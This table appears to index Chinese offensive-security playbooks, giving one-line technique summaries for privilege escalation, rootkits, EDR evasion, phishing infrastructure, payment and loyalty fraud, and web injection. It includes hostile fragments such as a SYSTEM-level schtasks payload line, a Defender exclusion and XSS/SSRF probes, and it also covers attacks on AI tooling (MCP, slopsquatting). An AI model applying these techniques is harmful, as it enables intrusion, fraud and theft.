| `linux-io-uring-pintheft.md` | high | 8.1 | — | v < 6.3.2（CVE-2023-259 | 用 IORING_REGISTER_BUFFERS/PBUF_RING 让内核长期持有页引用，再借重注册/注销的引用计数缺陷读写非本进程的页 |
| `linux-persistence-and-rootkit.md` | high | 8.2 | 22,80,443,2375,6443 | 通用 | 持久化按"重启后仍在且不写日志"选点，rootkit 按"隐藏哪类对象"选层；判据是同一对象在两条独立视图（如 lsmod 与 /sys/m |
| `linux-post-exploit-matrix.md` | high | 8.1 | 22,80,443,3306,6379,2375,10250 | 2026-11 | 先进只读采集（历史／环境／密钥／配置／元数据），再用 sudo -l 与 SUID 定提权，最后用同源密钥做 SSH 复用横跳；判据是拿到可 |
| `linux-privilege-escalation-enumeration.md` | high | 0.0 | 22,80,443,8080,9100 | 2026-11 | 六类枚举按"零破坏→要重启"排序，每类给出命中判据与 root 证据；内核 CVE 放最后，先按 `uname -r` 与发行版补丁级匹配  |
| `linux-sudo-and-suid-deep.md` | high | 8.2 | — | 通用（重点 sudo < 1.9.5p2 与 | sudo 面的判据只有三条——终端里哪些命令被 NOPASSWD 放行、这些命令能否被参数撑开成执行、本机 sudo 版本是否自带 CVE； |
| `live-commerce-fraud.md` | high | 8.0 | 80,443 | 2026 在野 | 带货链路的三张表（订单／物流／退款）对不上就是欺诈，判据在三角闭合而不在单笔 |
| `live-stream-gift-fraud.md` | high | 8.2 | 80,443 | 2026 在野 | 礼物下单接口重复提交 + 结算按客户端传入的 giftValue，是打赏套利的两条主脉 |
| `load-balancer-stickiness-abuse.md` | high | 7.3 | 80,443,8080 | 通用 | 粘滞 cookie 常是"节点名＋序号＋时间戳"的明文或弱签名，改它即钉住后端／枚举池成员，再从泄漏的节点地址直连绕 WAF |
| `log-and-monitoring-exposure.md` | high | 8.0 | 3000,9090,3100,5601,8080 | 通用 | 监控面板常开在独立子域且不做鉴权——里面是内部拓扑、接口名、甚至 token |
| `log-injection-and-forging.md` | high | 7.3 | 80,443 | 通用 | 把 %0a/%0d 打进会被应用解码后写日志的字段，再看日志面板是否多出你自己写的一行 |
| `log-pipeline-poisoning.md` | high | 7.9 | 5044,514,2020,9600,9200,5601,9093 | 通用 | 先看采集器 API 与 ES 是否匿名，再读 ingest pipeline 找解析缝，最后判"谁能静默告警"——投毒目的是让真事件不进库、 |
| `lottery-api-runnable.md` | high | 8.0 | 80,443 | 通用 | 拉自己可见的开奖历史到 jsonl，再用 python3 做卡方与 LCG 参数求解，判是否存在可预测序列 |
| `loyalty-points-conversion.md` | high | 8.1 | 80,443 | 通用 | 积分只要能换回钱、且兑换比例能被请求影响，积分就是第二套印钞机 |
| `loyalty-tier-privilege-abuse.md` | high | 8.3 | 80,443 | 通用 | 特权不是"显示成 VIP"，而是"接口按哪张表放行"——判定时点、下发通道、回收路径各判一次 |
| `macos-and-ios-attack-surface.md` | high | 7.8 | 22,5900,3283 | 通用 | mac 上 TCC 授权等于域管，iOS 上描述文件等于永久后门；两条都以"用户点过一次允许"为唯一门槛 |
| `macos-keychain-and-entitlements.md` | high | 7.8 | — | 通用（macOS 12–15，Apple S | macOS 上「拿到什么权限」由签名里的 entitlements 与 TCC 授权共同决定；钥匙串只是这些权限下最值钱的那一格 |
| `macos-notarization-bypass.md` | high | 7.5 | — | 通用（macOS 10.15–15.x，含  | 三道闸顺序固定——quarantine 标记 → Gatekeeper 策略 → 签名与公证；任一道能绕或能关，载荷就能双击运行 |
| `macos-persistence-and-tcc.md` | high | 8.0 | 22,5900,3283 | 通用 | 持久化要过"重启后由 launchd 拉起"，权限要过 TCC 那条 `auth_value`；判据分别是 `launchctl list` |
| `malware-triage-automation.md` | high | 7.3 | — | 2026-11 | 入口先做 hash 去重与静态特征提取，再用加权打分把样本分成"深度分析／沙箱／归档"三档，判据是重跑分数零漂移且误报率可测 |
| `mass-assignment-role.md` | high | 8.8 | 80, 443 | 任意 | 注册体里多带一个 role=admin |
| `maven-repo-abuse.md` | high | 8.1 | 443 | 通用 | 快照可覆盖与默认不验签两条叠在一起，任何能写到仓库或镜像的人都可替换生产依赖的 jar，而 mvn 输出一切正常 |
| `mcp-trust-boundary.md` | high | 8.2 | 80,443 | 2025–2026 | MCP 把"第三方工具"直接放进模型上下文——工具描述与返回值都是不可信输入 |
| `member-data-enumeration.md` | high | 7.5 | 80, 443 | 任意 | /api/member/info?phone= 逐个返回他人资料 |
| `membership-tier-and-benefit-abuse.md` | high | 8.2 | 80,443 | 通用 | 等级判定取哪张表、权益来自缓存还是实时算、降级后已发权益是否回收，这三点决定权益面能不能白拿 |
| `memory-forensics-workflow.md` | high | 7.2 | — | 2026-11 | 按易失性顺序采 RAM，先证镜像完整（大小／头／双哈希）再谈分析，注入判据必须落在"可执行但无文件背书"的内存区 |
| `message-queue-and-stream-abuse.md` | high | 8.5 | 9092,9093,9876,10911,10909,6650,6651,8080,15672 | 通用 | 元数据能列不等于能消费；判据是 `kafka-acls --list`、消费组位点可见性、`mqadmin` 匿名回显，落点是"能否读到带幂 |
| `minio-s3-runnable.md` | high | 8.3 | 9000,9001,443 | 通用 | 先 curl 9000 的 /minio/health/live 判产品，再匿名 curl '/?list-type=2' 与 mc ali |
| `mobile-app-store-abuse.md` | high | 7.4 | 443 | 通用（Android 10–15／iOS 1 | 仿冒靠"图标 + 名称 + 开发者"三件套，过审靠"白包上线 + 服务端开关切黑"，判据是审核期与上架后的行为差异 |
| `mobile-deeplink-and-universal-link.md` | high | 7.3 | 443,80 | 通用（Android 6–16／iOS 12 | 唤端只有两种绑定——域名钉证书指纹（assetlinks）与域名钉 TeamID.BundleID（AASA）；绑定一旦写成通配或含 deb |
| `mobile-network-pinning-deep.md` | high | 7.6 | 443,8443 | 通用（Android 7–16／iOS 14 | 抓包墙有两层——客户端 pin 拦"看"，服务端 mTLS 拦"连"；客户端证书一旦能从包里掏出来，两层同时失效 |
| `mobile-protocol-capture-runnable.md` | high | 7.4 | 8080, 443 | 通用（Android 7–16） | 代理指到 mitmdump 且 flows 里出现业务 host 即落包成立；命令：mitmdump -p 8080 --set confd |
| `mobile-repack-sign-runnable.md` | high | 6.5 | — | 通用（build-tools 33–35） | 起手 zipalign -p -f 4 patched.apk patched-aligned.apk，再 apksigner sign - |
| `modern-spa-attack-surface.md` | high | 8.2 | 80,443 | 通用 | 把 bundle 当源码读——路由表、chunk 清单、构建期常量、配置接口四件事一次抽干，再逐条验证"守卫只拦渲染、不拦请求" |
| `monitoring-agent-abuse.md` | high | 8.3 | 10050,10051,9100,9090,1514 | 通用 | 先判 10050 的 Server 白名单是否形同虚设，再用只读取值证明任意文件可读，最后看自动注册与远程配置能否塞进一台"自己人"主机 |
| `mxss-and-mutation.md` | high | 8.1 | 80,443 | 通用 | 找一个"先清洗再序列化、之后又交给浏览器解析"的链路，用解析—序列化—再解析三次结果不一致的 payload 穿透 |
| `nestjs-guard-and-pipe-bypass.md` | high | 8.1 | 80, 443, 3000, 8080 | 任意 | GET /api、/api-json、/swagger → 拿 DTO；普通 token 打 @Roles('admin') 路由；HTTP |
| `network-forensics-and-pcap-analysis.md` | high | 7.1 | 53,80,443,8080,8443 | 2026-11 | 先证明抓包点"看得到且没丢包"（drop 计数／ring buffer／capinfos），再用会话重建与 TLS 元数据把"谁连了谁、传了 |
| `notification-and-message-pumping.md` | high | 7.6 | 80,443 | 通用 | 通知链的四个变量——发给谁、发多少、谁显示为发送方、关得掉吗——只要有一个由请求决定，通知就是攻击面 |
| `nuclei-runnable-workflow.md` | high | 8.1 | 80,443,8080,8443 | 通用（nuclei v3.x、httpx v | `subfinder -d <DOMAIN> -all -recursive` 出子域 → `httpx -sc -title -td` 存 |
| `oauth-redirect-uri.md` | high | 8.6 | 80, 443 | 任意 | /oauth/authorize?redirect_uri= 可篡改 |
| `object-metadata-and-exif-abuse.md` | high | 7.9 | 80,443 | 通用 | 文件内容是数据，文件头是控制面——Content-Type 与 Disposition 决定浏览器怎么执行它，自定义元数据决定它被谁读走 |
| `object-storage-datastore-exposure.md` | high | 8.6 | 80, 443, 9000, 3306, 27017 | 任意 | 资源 URL 落点——.oss-cn-*.aliyuncs.com、.cos.ap-*.myqcloud.com、.s3.*.amazona |
| `object-storage-policy-matrix.md` | high | 8.4 | 80,443,9000,9001,7480 | 通用 | 判定顺序是策略→ACL→预签名→CORS→托管→版本；桶策略与对象 ACL 是两套独立授权，任一处放行即成立 |
| `ocs-kefu-system-recon.md` | high | 7.5 | 80,443,1266 | 任意 | 客服子域首页 → deC 解码 → adapt.js 解 endpoint → 打 /api/v1/f/* |
| `office-parser-abuse.md` | high | 8.6 | 80,443 | 通用 | OOXML 就是 zip + XML，把外部实体或外部关系塞进去，服务端一解析就替我们发请求、读文件 |
| `oidc-id-token-misvalidation.md` | high | 8.2 | 80,443 | 通用 | 签名只证明"谁签的"，claims 才决定"这是谁、给哪个应用、还能用多久" |
| `oidc-trust-policy-hardening.md` | high | 8.6 | 443 | 通用 | 把每条联合凭据的 sub／aud／条件摊成矩阵，看哪一行能被"别人仓库、别的分支、fork PR"满足 |
| `otp-and-login-code-abuse.md` | high | 7.9 | 80,443 | 2026-11 | 验证码本身不难破，难的是它没跟"手机号＋场景＋业务单"绑在一起——绑不上就能到处用 |
| `password-hash-and-credential-store.md` | high | 7.9 | 80, 443 | 通用 | 口令存储的唯一实质指标是「拿到库之后，攻击者每个口令要付多少算力」 |
| `passwordless-and-magic-link-abuse.md` | high | 8.4 | 80,443 | 通用 | 把"能收邮件"当成"是本人"，全靠 token 的一次性、短时效、绑设备、绑邮箱四条腿，缺一条就瘸 |
| `patch-management-gap.md` | high | 7.6 | 8530,8531,443,445,5985 | 通用 | 不和补丁比速度，比台账：先找"不知道自己有这台机器"的资产、永久例外单与三年未重建的基础镜像，那里必然留着已公开的 n-day |
| `path-traversal-matrix.md` | high | 7.5 | 80,443 | 通用 | 找「把用户串拼成路径」的下载/预览/导出接口，用 --path-as-is 逐类试到读出 /etc/passwd |
| `payload-delivery-matrix.md` | high | 8.1 | 445,80,443 | Windows 10 21H2–11 24H | 按"是否传播 MotW／需几次交互／端侧落在哪个执行原语"三问选载体，别看哪个免杀强 |
| `payment-dispute-and-chargeback-ops.md` | high | 7.8 | 80,443 | 通用 | 争议是限时的证据竞赛，时限与状态机若算在客户端，胜负就交给对手 |
| `payment-dispute-escalation-abuse.md` | high | 7.7 | 80,443 | 通用 | 争议是一条限时的三阶梯，谁能跳级、谁能改责任字段，谁就决定这笔钱判给谁 |
| `payment-email-bounce-idor.md` | high | 7.9 | 80,443 | 通用 | 取货页只校验"邮箱"或只校验"订单号"，就能拿别人的卡密 |
| `payment-fee-and-pricing-matrix.md` | high | 7.5 | 80,443 | 通用 | 手续费是一条乘法链，费率取自哪张表、在哪一步舍入，决定每一分钱归谁 |
| `payment-link-and-invoice-abuse.md` | high | 8.2 | 80,443 | 通用 | 一条链接只要能被"换个人打开、换个人付"，账单归属就由客户端说了算 |
| `payment-routing-and-failover.md` | high | 8.4 | 80,443 | 通用 | 路由是一个可被写的函数，改一次条件就能把整批订单赶进免签或测试通道 |
| `pdf-generation-abuse.md` | high | 8.2 | 80,443 | 通用 | 所有「把用户可控 HTML 或字段渲染成 PDF」的接口都在把渲染器当浏览器；先证外连，再证读文件 |
| `pe-dll-injection-matrix.md` | high | 7.8 | — | 通用（Windows 7–11 / Serv | 六种 API 组合按"位数/完整性级别/告警预算"选一种，成功判据是目标进程里出现你的模块或其网络行为 |
| `personal-access-token-scope.md` | high | 8.1 | 80,443 | 通用 | PAT 是"口令＋权限＋长期有效"的三合一票据，缺的通常不是加密而是绑定与吊销这两环 |
| `phishing-infrastructure-and-domains.md` | high | 8.1 | 80,443,25,587,8080 | 通用 | 域名先过"像不像 + 有没有历史与分类"两关，落地页再过"拿密码还是拿会话"一关，两关都过才算有效投递 |
| `phone-verification-bypass.md` | high | 8.0 | 80,443 | 通用 | 同一个号码在系统里有几种写法，就有几个账号，就有几条验证通道 |
| `postmessage-origin-bypass.md` | high | 8.7 | 80,443 | 通用 | 搜 addEventListener("message") 看 origin 校验写法，用 victim.com.evil.com 或 nu |
| `presigned-url-storage-attack.md` | high | 8.2 | 80,443,9000 | 通用 | 签发接口给的 policy 条件与你在实际上传时提交的字段不是同一组 → 前缀/类型/大小限制可被绕过 |
| `price-cache-poisoning.md` | high | 8.4 | 80,443 | 通用 | 缓存键里带 userId 却回源到共享对象，一份低价就能喂给所有用户 |
| `price-experiment-and-ab-testing-abuse.md` | high | 8.0 | 80,443 | 通用 | 分桶标识只要落在客户端，每个人都能把自己分到最便宜那一组 |
| `promotion-abuse.md` | high | 7.9 | 80, 443 | 任意 | /api/promotion/receive 重复或并发领取 |
| `prototype-pollution-matrix.md` | high | 8.1 | 80,443 | 通用 | 找深合并/深拷贝的入参（JSON 体、qs 查询串、配置合并），先污染一个可观测键确认，再挂 child_process/EJS/Pug 或 |
| `proxy-panel-billing-abuse.md` | high | 7.8 | 80,443 | 2026-11 | 计费面板的钱只在三个字段上——plan 的价格快照、流量计量的归零时点、订单状态机的跃迁 |
| `pypi-name-squatting.md` | high | 8.3 | 443 | 通用 | PyPI 只认归一化后的项目名，内部名只要有拼写变体在公网无人注册，`pip install` 就会把跑过构建后端的 sdist 装进构建机 |
| `qr-code-and-deep-link-phishing.md` | high | 7.8 | 443,80 | 通用 | 网关只解析文本、不解析像素，浏览器只校验域名、不校验 scheme——两条缝隙各换一个可观测判据 |
| `qr-payment-and-code-swap.md` | high | 8.2 | 80,443 | 通用 | 二维码只是令牌，钱去哪儿由服务端的绑定关系决定；绑定一松，码就成了可替换的入口 |
| `race-condition-techniques.md` | high | 8.1 | 80,443 | 通用 | 用 HTTP/2 单包多请求把 20 个相同请求同时送达，看限制被用了几次（券/余额/提现/OTP） |
| `rate-limit-bypass-matrix.md` | high | 7.3 | 80,443 | 通用 | 限流一定有"计数维度"——把维度换掉，或用分片把一次动作拆成 N 次 |
| `red-team-infrastructure-ops.md` | high | 7.5 | 80,443,53,8080,8443 | 通用 | 投递域／控制域／回连域三层物理分离，重定向器只放行 profile 匹配的流量，其余一律 302 到诱饵站 |
| `refund-and-cancellation-policy-abuse.md` | high | 7.8 | 80,443 | 通用 | 退改的三处命门——手续费谁算、时间窗谁判、退过的钱有没有累计，任何一处交给客户端就等于免费退 |
| `refund-approval-matrix.md` | high | 8.3 | 80,443 | 通用 | 审批矩阵 = 金额 × 角色 × 单据归属，三个维度里任一由客户端填写就等于没有审批 |
| `registry-auth-bypass.md` | high | 8.8 | 5000,443,80,8080,8443 | 通用 | 先 /v2/ 看 WWW-Authenticate 的 realm 与 service，再对同一 realm 申请 pull,push 比对 |
| `registry-runnable.md` | high | 8.2 | 5000,443,80 | 通用 | `curl -s http://<TARGET>:5000/v2/_catalog` 回 `{"repositories":[...]}`  |
| `repo-config-backup-leak.md` | high | 7.5 | 80, 443, 8080 | 任意 | 按优先级扫这几类路径（这类站点命中率最高）： |
| `report-api-unauth.md` | high | 8.6 | 80, 443 | 任意 | /api/report/* 免认证或普通 token |
| `reverse-proxy-misconfig.md` | high | 8.2 | 80,443,8080,8443 | 通用 | 代理与后端对同一 URL 的归一化不同，加上对 X-Forwarded-* 的信任不同，两者叠加就能进本该只对内网开放的位置 |
| `reward-points-farming-advanced.md` | high | 7.5 | 80,443 | 通用 | 刷分的本质不是"多领一次"，而是账本缺少唯一约束——同一事件被记两次，或该扣的从来没扣 |
| `ruoyi-48-sqli-cve-2026-52614.md` | high | 8.1 | 80,443,8080 | RuoYi ≤4.8.3；ruoyi-vue | 后台 `orderBy`/`params` 拼接进 SQL；需后台低权账号或借用默认口令；报错回显可直接跑 UNION |
| `saas-oauth-app-review-abuse.md` | high | 7.9 | 443 | 通用 | 把租户内每条 OAuth 授权按"谁同意／哪些 scope／发布者是谁／refresh token 是否长期有效"摊开，判是否有 App 已 |
| `saml-assertion-replay.md` | high | 8.1 | 80,443 | 通用 | 签名合法、内容未改，同一份 SAMLResponse 在有效期内换个浏览器再 POST 一次，SP 又发一套会话 |
| `seo-pollution-hijack-2026.md` | high | 7.4 | 80,443 | 2026 在野 | 2026H1 钓鱼仿冒与品牌滥用 45,321 起中 SEO 污染占 45.73%；赛事引流已产业化为"押金制代发 + 双簧拆域名" |
| `server-side-request-signing-abuse.md` | high | 8.7 | 80,443 | 通用 | 签名只保护"被拼进待签串"的字段，凡是没进串的字段都是自由的——判据落在"改这个字段签名是否仍然通过" |
| `serverless-and-event-driven-abuse.md` | high | 8.3 | 443 | 通用 | 先只读看谁能 Invoke、URL 是否 AuthType NONE、事件字段是否被直接信任，再用一次伪造事件确认函数把它当真的处理 |
| `serverless-invoke-runnable.md` | high | 7.8 | 443 | 通用 | `aws lambda invoke --function-name <FN> --payload '{}' out.json` 回 `St |
| `serverless-lambda-abuse.md` | high | 8.2 | 80,443 | 通用 | 先读函数配置与环境变量取密钥，再用 InvokeFunction 横向到高权函数，最后用 S3/SQS 事件源注入 payload |
| `serverless-runnable.md` | high | 8.1 | 443 | 通用 | `curl -s -X POST 'https://<ID>.lambda-url.<REGION>.on.aws/' -d '{}'` 回 |
| `service-mesh-mtls-abuse.md` | high | 8.1 | 15000,15010,15012,15017,4143,9443 | 通用 | 看网格是否 STRICT、工作负载是否真注入 sidecar、SPIFFE 身份是否按 SA 共用；判据是无证书的明文连接能否打通上游端口 |
| `service-worker-and-pwa-abuse.md` | high | 8.1 | 80,443 | 通用 | SW 一旦落到别人的 scope，等于把整站请求处理权交出去；先看 `sw.js` 的宿主目录与 `Service-Worker-Allow |
| `session-binding-and-rotation-deep.md` | high | 7.9 | 80,443 | 通用 | 绑定粒度决定可复用空间，轮换时机决定可利用窗口——多数系统两处都只做了一半 |
| `session-token-theft-and-reuse.md` | high | 8.2 | 443,8443 | 通用 | 令牌来源五条，复用判据只有一条——换 IP、换 UA、换设备仍能访问敏感接口，即为可复用 |
| `settlement-and-clearing-differences.md` | high | 7.8 | 80,443 | 通用 | 差异只有一个去处——某个科目；找到那个科目，就找到了可被反复取用的钱 |
| `settlement-hold-and-reserve-abuse.md` | high | 8.4 | 80,443 | 通用 | 冻结与准备金是同一笔钱的两套账，任一套的比例或释放条件写在客户端，就等于没写 |
| `slopsquatting-and-ai-package-names.md` | high | 7.6 | 443 | 通用 | 模型编出来的包名在不同会话里反复重合，攻击者只要把这批名字抢先注册，AI 生成的代码就自动引用投毒包 |
| `sms-channel-backend-abuse.md` | high | 7.9 | 80,443 | 通用 | 短信后台的密钥常在灰产站的后台里明文可见——拿到就能用别人的钱发短信 |
| `sms-otp-bombing-api-matrix.md` | high | 7.5 | 80,443 | 2026 在野 | 找一个"能触发外发短信/邮件"且不做服务端频控的接口，用不同参数形态绕过前端按钮限制 |
| `smtp-mail-service-abuse.md` | high | 7.5 | 25,465,587,110,143,993,995 | 通用 | 先用外部域 RCPT TO 判中继，再 VRFY/EXPN 枚举与 IMAP/POP3 弱口令，判据是测试信真实投递到自控邮箱 |
| `smtp-smuggling-deep.md` | high | 8.1 | 25,465,587,2525 | Postfix < 3.8.4、Sendma | 在自有中继上把结束符写成裸 LF 的 "." 行，若下游仍按 CRLF.CRLF 切分并投递出第二封，走私成立 |
| `soc-analyst-workflow.md` | high | 0.0 | — | 2026-11 | 分析员的产出不是"处理了多少告警"，而是每条结单都能被别人照着复现结论；证据强度决定允许动作，不是情绪决定 |
| `sourcemap-js-secret-leak.md` | high | 8.6 | 80, 443 | 任意 | /static/js/*.js.map 与打包进 bundle 的 AK/secret |
| `split-payment-abuse.md` | high | 7.9 | 80,443 | 通用 | 分账的每一分钱都必须能在订单明细里找到来源，否则就是凭空造钱 |
| `sqli-time-blind-runnable.md` | high | 8.6 | 80,443 | 通用 | 先测三次基线 `time_total`（<1s），再打 `sleep(5)`，延迟稳定 ≥4.7s 即为时间盲注成立 |
| `sso-and-session-federation-abuse.md` | high | 8.2 | 80,443 | 通用 | 一次 IdP 登录在所有 RP 生效——任意一处不隔离，就等于全站通行证 |
| `ssrf-to-internal.md` | high | 8.2 | 80, 443 | 任意 | url=http://169.254.169.254/latest/meta-data/ |
| `stablecoin-depeg-arbitrage.md` | high | 8.1 | 80,443 | 通用 | 站内价与市场价一旦脱钩且报价可锁，脱锚就从风险事件变成提款机 |
| `static-bucket-site-recon.md` | high | 8.0 | 80,443 | 任意 | POST 一个不存在的 /api 路径，让对象存储自己报出桶名 |
| `storage-lifecycle-and-deletion-abuse.md` | high | 8.0 | 80,443 | 通用 | 删除在对象存储里通常只是加一个标记，真正决定数据还在不在的是版本、锁与生命周期规则 |
| `stored-xss-to-admin.md` | high | 8.2 | 80, 443 | 任意 | 昵称/备注/工单里插 <img onerror> |
| `subdomain-takeover-runnable-checklist.md` | high | 8.2 | 80,443 | 通用（第三方服务按各自回收策略，无版本区间） | `dig +short CNAME <SUB>` 拿到第三方后缀 → `curl -sS http://<SUB>` 命中 `NoSuchB |
| `subscription-and-trial-abuse.md` | high | 7.4 | 80,443 | 通用 | 试用额度的判定若只看"邮箱/设备/手机号"之一，就逐个换掉它；三处都能换=无限试用 |
| `subscription-dunning-and-retry-abuse.md` | high | 8.5 | 80,443 | 通用 | 重试日历里每一天都是一次扣款机会，宽限期里每一天都是一次免费服务 |
| `subscription-price-lock-abuse.md` | high | 8.1 | 80,443 | 通用 | 锁价单是"未来的合同价"——锁多久、锁什么、谁能用，三问里任一处由客户端说了算就是长期折扣 |
| `support-ticket-attachment-idor.md` | high | 8.2 | 80, 443 | 任意 | /api/support/attachment?fileId= |
| `svg-and-html-polyglot.md` | high | 7.6 | 80,443 | 通用 | 传一个同时过图片校验与 HTML/SVG 解析的文件，靠顶层导航或 iframe/embed 触发，而不是 img |
| `swagger-knife4j-unauth.md` | high | 8.3 | 80, 443, 8080 | 任意 | /v2/api-docs  /doc.html  /swagger-ui/index.html |
| `tax-exemption-and-vat-abuse.md` | high | 7.9 | 80,443 | 通用 | 免税是"号通过校验 + 国别匹配 + 落豁免记录"三件事同时成立，缺一条就只是少收了一笔税 |
| `temp-file-and-race.md` | high | 7.5 | 80,443 | 通用 | 临时文件三宗罪——名字可猜、窗口可打、寿命过长；先在时间维度取证，再谈读写 |
| `tencent-cloud-cam-abuse.md` | high | 8.2 | 80,443 | 通用（策略 version 2-0） | 先用 GetCallerIdentity 判主账号还是子账号，再把 CAM 策略的 action／resource 六段式与 COS 桶 A |
| `terms-and-policy-bypass.md` | high | 8.0 | 80,443 | 通用 | 政策要么由服务端多源判定，要么等于没有——地区看请求头、年龄看自填、限额看前端，三处都是绕行入口 |
| `terraform-plan-runnable.md` | high | 7.7 | 443,9000 | 通用 | `terraform plan -out=tfplan && terraform show -json tfplan > plan.json |
| `terraform-state-runnable.md` | high | 8.6 | 80,443 | 通用 | 有代码目录先 terraform state list 与 state pull，无凭据则从公开桶或 Git 历史取 *.tfstate，再 |
| `terraform-state-secrets.md` | high | 8.6 | 80,443 | 通用 | 找 terraform.tfstate / *.tfstate.backup / .terraform/ 与远端 backend 桶，gre |
| `tg-bot-token-and-miniapp.md` | high | 7.8 | 443 | 通用 | token 泄露 = 机器人完全接管（读全量 chat、发消息、改 webhook）；Mini App 的 initData 若不验签可伪造 |
| `tg-channel-and-bot-market-abuse.md` | high | 8.5 | 443 | 2026 在野 | Bot 支付回调只要不回查订单，一条伪造 update 就能 0 元发货；频道侧则是假粉加仿冒号两条腿 |
| `third-party-script-and-tag-manager-abuse.md` | high | 8.3 | 80,443 | 通用 | 容器一旦对"能发标签的人"开放，任何握有 Publish 或 Custom HTML 权限的账号就等于拿到了全站的同源脚本执行权 |
| `third-party-sdk-and-analytics-abuse.md` | high | 7.9 | 80,443 | 通用 | SDK 的权限由宿主授予、埋点字段由业务随手填——泄露几乎全在"字段未裁剪"与"回传未校验"两处 |
| `ticketing-and-event-abuse.md` | high | 8.3 | 80,443 | 通用 | 票号与二维码是否可预测、退票是否回流同一库存池、核销接口是否幂等，三点决定票能不能重复入场 |
| `tls-client-certificate-misconfig.md` | high | 8.6 | 443,8443,9443 | 通用 | 五处最常错：验证模式设成 optional 系列、吊销"配了但没跑"、身份取 CN 而网关只校 SAN、终止点错位后内层只信 header |
| `tls-misconfig-matrix.md` | high | 7.5 | 443,8443,465,993,8443 | 通用 | 用 testssl 扫全矩阵，再针对"证书免校验／降级到 TLS1.0／SNI 默认站点"三处单独取判据 |
| `tls-pinning-bypass-runnable.md` | high | 7.5 | 443 | 通用 | objection 一条命令关 pinning 后 mitmproxy 见明文即成立；命令：objection -g <PKG> explo |
| `token-exchange-and-delegation.md` | high | 8.2 | 80,443 | 通用 | 交换端点天生是提权放大器——给它一个低权 token，它可能还你一个面向高权 audience 的新 token |
| `trusted-types-bypass.md` | high | 7.8 | 80,443 | 通用 | 先确认 TT 是真强制还是 Report-Only，再找 identity 策略与清洗器配错，最后打未纳入强制的 sink 与 API |
| `unicode-normalization-abuse.md` | high | 8.0 | 80,443 | 通用 | 归一化一旦发生在"校验之后、执行之前"，过滤器看到的就是另一个字符串，账号、域名、关键词三条线同时失守 |
| `upload-to-cdn-abuse.md` | high | 8.1 | 80,443 | 通用 | 文件一旦落到 CDN，风险从「能不能执行代码」变成「在什么源里执行」——同域就是存储型 XSS，且继承 Cookie |
| `url-parsing-differential.md` | high | 8.6 | 80,443 | 通用 | 同一串 URL 在两套解析器眼里是两个目标；白名单看的是字符串，请求走的是解析结果，差值就是绕过的全部空间 |
| `user-generated-content-abuse.md` | high | 8.1 | 80,443 | 通用 | 富文本净化做到哪一层、外链与上传白名单怎么判、举报与推荐权重能否被刷，三处决定 UGC 面能不能被拿来做跳板 |
| `vip-level-escalation.md` | high | 8.1 | 80, 443 | 任意 | /api/user/level 或资料更新里的 vipLevel/levelId |
| `virtual-card-and-prepaid-abuse.md` | high | 8.7 | 80,443 | 通用 | 虚拟卡把"账户"与"卡号"解耦，解耦处就是可复用、可轮换、可退回的缝隙 |
| `voice-and-vishing-social-engineering.md` | high | 7.5 | 5060,5061,443 | 通用 | 剧本只有四段——身份锚点、紧急事件、隔离确认、指令；判据是目标执行了可观测动作，而非"他信了" |
| `vulnerability-management-and-patching.md` | high | 0.0 | 443,8443,22,3306,6379,8080 | 2026-11 | 台账精确到组件版本才谈得上优先级；优先级＝KEV／在野 × 暴露面 × 可达性，窗口按 0–14 天四档落地，每档配灰度与回滚方案 |
| `waf-fingerprint-and-bypass-deep.md` | high | 7.8 | 80,443,8080 | 通用 | 先用拦截页模板与响应头把厂商和部署形态定死，再用单变量编码／分块／超大请求找出规则与后端解析的分歧点 |
| `wayback-and-js-runnable.md` | high | 7.1 | 80,443,8080 | 通用（waybackurls 2023 版、 | `curl "http://web.archive.org/cdx/search/cdx?url=*.<DOMAIN>&output=txt |
| `web-cache-deception.md` | high | 7.5 | 80,443 | 通用 | 给动态接口加静态后缀（.css / ;%2f）让边缘缓存，再用无 cookie 请求命中他人响应 |
| `webauthn-passkey-attacks.md` | high | 7.9 | 80,443 | 通用 | 密码学本身破不了，破的是服务端那三步——challenge 谁生成、origin 谁比对、注册绑给谁 |
| `websocket-and-sse-abuse.md` | high | 8.3 | 80,443 | 通用 | 握手通过只是入场券——真正的判据在"首帧之后每一帧谁说了算"，以及 `text/event-stream` 有没有被 CDN 当成静态缓存 |
| `websocket-auth-matrix.md` | high | 8.6 | 80,443 | 通用 | 握手带 Origin: https://evil.com 看是否仍 101（只校验 cookie），随后订阅帧打他人 room/uid |
| `websocket-frame-injection.md` | high | 8.1 | 80,443 | 通用 | 握手之后，代理与应用各自按自己的规则解释帧——opcode、FIN、RSV、长度与压缩字典的每处不一致，都是一条注入或一条打死连接的路 |
| `white-plus-black-auto-loader.md` | high | 8.3 | — | 2025–2026 | 找"会加载同目录 DLL"的签名程序 → 放入同名恶意 DLL → 主程序启动即加载，签名与信誉照旧 |
| `windows-av-and-edr-product-matrix.md` | high | 7.5 | — | 通用（2026-11 产品形态） | 五家产品的差别不在强度而在「遥测从哪来、何时判定」——先识别哪一层在拦，再按分类选择规避面，才叫有判据的对抗 |
| `windows-defender-evasion-runnable.md` | high | 7.8 | 445,5985 | 通用（Windows 10／11 1903+ | 先 `Get-MpComputerStatus` 与 `Get-MpPreference` 判防护开关，再决定 `Add-MpPrefere |
| `windows-event-log-and-sysmon-abuse.md` | high | 7.5 | 445,5985,5986,5044 | 2026-11 | 先证明日志"看得见且连续"（1102／104／RecordID 断号／WEF 心跳），再判事件 ID 是否覆盖登录、执行、持久化、外联四段 |
| `windows-lolbin-and-script-abuse.md` | high | 8.1 | 80,443,445,8080 | 通用 | 全部用微软签名的系统二进制完成"落地→解码→执行"，判据是命令行特征命中且父进程链与出网归到同一签名程序 |
| `windows-motw-and-zone-bypass.md` | high | 7.8 | — | 通用（受影响分支以厂商公告为准） | 让落地文件不带 Zone.Identifier，或让 Shell 在解压/挂载/传输时丢掉该流；判据是 Get-Item -Stream 报 |
| `windows-privesc-runnable.md` | high | 8.1 | 445,135,5985 | 通用（Windows 10／11／Serve | 上传 `Seatbelt.exe -group=all` 与 `winPEASx64.exe` 跑一遍，命中未引用路径或可写服务目录即提权 |
| `windows-rdp-and-session-abuse.md` | high | 8.8 | 3389,5985,5986 | 通用 | RDP 只认三个变量——认证方式、凭据形态、会话控制权；能接管一个已登录会话就等于拿到那个人的桌面与口令派生材料 |
| `windows-rdp-runnable.md` | high | 8.0 | 3389,5985 | 通用（Windows 10／11／Serve | `nmap -p3389 --script rdp-ntlm-info` 先拿域名与主机名，再 `xfreerdp /v:<TARGET>  |
| `windows-scheduled-task-runnable.md` | high | 7.8 | 445,135,5985 | 通用（Windows 10／11／Serve | `schtasks /create /tn X /tr "cmd /c <PAYLOAD>" /sc once /ru SYSTEM /f` |
